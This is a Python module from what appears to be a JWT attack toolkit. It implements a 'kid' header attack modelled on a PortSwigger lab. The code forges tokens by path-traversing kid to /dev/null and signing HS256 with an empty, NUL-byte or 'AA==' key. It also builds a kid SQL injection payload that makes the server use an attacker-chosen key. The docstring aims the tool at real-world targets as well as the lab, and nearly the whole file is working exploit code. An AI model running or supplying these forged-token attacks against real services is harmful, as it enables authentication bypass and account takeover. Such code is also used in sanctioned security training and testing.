"""F. kid header path traversal / injection (PortSwigger Lab 6).

The server treats `kid` as a filename and loads that file's contents as the
verification key. Point kid at a file whose contents we control/know:
  * /dev/null  -> empty key  -> sign HS256 with empty secret
  * traverse to a predictable static file and sign with its known bytes
Also emits kid SQLi and kid LFI variants for real-world targets.
"""
from __future__ import annotations

from ..jwt_codec import JWT
from .base import Attack, Candidate, Context

# kid values that resolve to "no bytes" -> HMAC key = b""
_NULL_KIDS = [
    "../../../../../../../dev/null",
    "../../../../../../../../../../dev/null",
    "/dev/null",
    "../../../../../../etc/hostname",  # sometimes predictable, but /dev/null is the classic
]


class KidTraversal(Attack):
    name = "kid-traversal"
    description = "Point kid at /dev/null (empty key) and HS-sign with b''."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        return "kid" in jwt.header

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        out: list[Candidate] = []
        payload = self._payload(jwt, ctx)

        # 1) classic: kid -> /dev/null, key is empty string, alg HS256
        for kid in _NULL_KIDS:
            header = dict(jwt.header)
            header["kid"] = kid
            header["alg"] = "HS256"
            forged = JWT(header=header, payload=dict(payload))
            token = forged.resign(alg="HS256", key=b"")
            out.append(Candidate(token=token, attack=self.name,
                                 note=f"kid={kid} key=empty"))

        # 2) some setups read /dev/null as a literal newline-less empty; also try
        #    signing with a single NUL byte and the base64 of empty.
        for key_bytes, label in ((b"\x00", "NUL byte"), (b"AA==", "b64('')-as-key")):
            header = dict(jwt.header)
            header["kid"] = "../../../../../../../dev/null"
            header["alg"] = "HS256"
            forged = JWT(header=header, payload=dict(payload))
            token = forged.resign(alg="HS256", key=key_bytes)
            out.append(Candidate(token=token, attack=self.name, note=f"kid=/dev/null key={label}"))

        # 3) kid SQL injection -> make the query return a key we control (union select 'k')
        sqli_kid = "aaa' UNION SELECT 'attacker'-- -"
        header = dict(jwt.header)
        header["kid"] = sqli_kid
        header["alg"] = "HS256"
        forged = JWT(header=header, payload=dict(payload))
        out.append(Candidate(token=forged.resign(alg="HS256", key=b"attacker"),
                             attack=self.name, note="kid SQLi returns 'attacker'"))

        return out
